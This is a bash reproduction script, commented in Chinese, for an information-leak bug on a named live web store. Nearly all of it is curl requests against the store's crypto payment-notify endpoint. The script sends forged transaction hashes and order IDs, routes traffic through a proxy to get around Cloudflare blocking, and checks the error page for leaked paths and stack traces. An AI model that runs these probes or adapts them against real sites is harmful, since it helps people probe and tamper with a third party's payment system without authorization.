#!/usr/bin/env bash
# HCTopup 商城 /crypto/notify 缺 orderId 未捕获异常信息泄露 —— 复现脚本
# 用法: T=https://store.hctopup.com P=http://127.0.0.1:17890 bash this.sh
#   直连 CF 边缘会被统一 403，故默认走出口代理；能直连则 P= 置空（脚本自动去掉 --proxy）
set -u
T="${T:-https://store.hctopup.com}"
P="${P:-}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PR=(); [ -n "$P" ] && PR=(--proxy "$P")

echo "== 0) 正控（必须 200 大页面，403/548B 说明出口被 CF 挑拣，换出口或重试）"
curl -sk "${PR[@]}" -A "$UA" -o /dev/null -w 'CTRL %{http_code} %{size_download}\n' "$T/api/products"

echo "== 1) 主判据：GET /crypto/notify?txHash=0xabc（无 orderId）"
curl -sk "${PR[@]}" -A "$UA" -o r1.html -w 'MAIN %{http_code} %{size_download}\n' "$T/crypto/notify?txHash=0xabc"
if grep -q 'Undefined array key' r1.html; then
  echo "HIT: $(grep -o 'Undefined array key [^<]*' r1.html | head -1)"
else
  echo "MISS: 未出现 Undefined array key（先看步骤 0 正控是否 403）"
fi

echo "== 2) 确定性：换参数名，仍应 500/6625B 同一文案"
for Q in 'nonce=1' 'foo=bar' 'txHash[]=1&txHash[]=2'; do
  curl -sk "${PR[@]}" -A "$UA" -o /dev/null -w "%{http_code} %{size_download}  ?$Q\n" "$T/crypto/notify?$Q"
done

echo "== 3) 阳性对照：带 orderId 异常消失（桩式回执 SUCCESS，勿当成本条漏洞）"
curl -sk "${PR[@]}" -A "$UA" -w '\nHTTP %{http_code} %{size_download}\n' \
  "$T/crypto/notify?orderId=2026110990946&txHash=0xabc"

echo "== 4) 边界：500 页是否泄露路径/堆栈/配置（应为 0）"
grep -Eci '/www|/var|vendor/|stack|trace|\.php|line [0-9]+' r1.html || true
rm -f r1.html